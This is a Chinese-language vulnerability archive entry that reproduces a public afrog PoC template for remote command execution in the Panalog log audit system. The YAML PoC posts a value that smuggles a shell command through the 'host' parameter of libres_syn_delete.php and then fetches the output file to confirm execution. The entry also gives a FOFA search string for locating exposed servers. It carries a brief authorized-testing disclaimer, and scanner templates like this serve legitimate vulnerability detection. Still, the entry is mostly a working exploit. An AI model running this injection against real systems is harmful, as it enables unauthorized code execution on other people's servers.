---
title: 'panalog-libres-syn-delete-rce: Panalog大数据日志审计系统libres_syn_delete.php存在命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panalog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panalog-libres-syn-delete-rce.yaml
biupoc_url: https://poc.biu.life/ti/s5fXbTq-vcEbxZImTTcccRMQt47Qx4iUiQSpT1Y5rNCj5yiCbTOwPgreRbYCpptZlXC6EQvvXZu_uMT-wMw5cckZJvPT9uOafZ23TXxhcuVbJaAQNGzeUQGBmiSf37TxG3T870OeA8a8uDc_dIsdlmIyN05nCLNx
references:
- https://bbs.huaweicloud.com/blogs/422306
- https://github.com/adysec/POC/blob/main/wpoc/Panalog/Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flibres_syn_delete.php%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://github.com/Sec-Fork/POC-20240918/blob/main/Panalog/Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flibres_syn_delete.php%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://www.toutiao.com/article/7337512387152757248/
- https://cn-sec.com/archives/2500988.html
- https://cn-sec.com/archives/2503241.html
- https://blog.csdn.net/2401_86951451/article/details/142150688
- https://www.ddpoc.com/DVB-2024-7431.html
---

# panalog-libres-syn-delete-rce: Panalog大数据日志审计系统libres_syn_delete.php存在命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s5fXbTq-vcEbxZImTTcccRMQt47Qx4iUiQSpT1Y5rNCj5yiCbTOwPgreRbYCpptZlXC6EQvvXZu_uMT-wMw5cckZJvPT9uOafZ23TXxhcuVbJaAQNGzeUQGBmiSf37TxG3T870OeA8a8uDc_dIsdlmIyN05nCLNx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panalog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Panabit-Panalog"

## PoC

```yaml
id: panalog-libres-syn-delete-rce

info:
  name: Panalog大数据日志审计系统libres_syn_delete.php存在命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: app="Panabit-Panalog"
  reference:
    - https://mp.weixin.qq.com/s/oj-ehgQV_zZgVxXznSUSVw
  tags: panalog,rce
  created: 2024/02/21

set:
  filename: randomInt(2000000, 2100000)
rules:
  r0:
    request:
      method: POST
      path: /content-apply/libres_syn_delete.php
      body: token=1&id=2&host=|id >{{filename}}.txt
    expression: response.status == 200 && response.body.bcontains(b'"yn"')
  r1:
    request:
      method: GET
      path: /content-apply/{{filename}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_panalog-libres-syn-delete-rce-panalog大数据日志审计系统libres-syn-delete-php存在命令执行.yaml`](../../pocs/2025/2025_panalog-libres-syn-delete-rce-panalog大数据日志审计系统libres-syn-delete-php存在命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panalog-libres-syn-delete-rce.yaml
- https://bbs.huaweicloud.com/blogs/422306
- https://github.com/adysec/POC/blob/main/wpoc/Panalog/Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flibres_syn_delete.php%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://github.com/Sec-Fork/POC-20240918/blob/main/Panalog/Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flibres_syn_delete.php%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://www.toutiao.com/article/7337512387152757248/
- https://cn-sec.com/archives/2500988.html
- https://cn-sec.com/archives/2503241.html
- https://blog.csdn.net/2401_86951451/article/details/142150688
- https://www.ddpoc.com/DVB-2024-7431.html
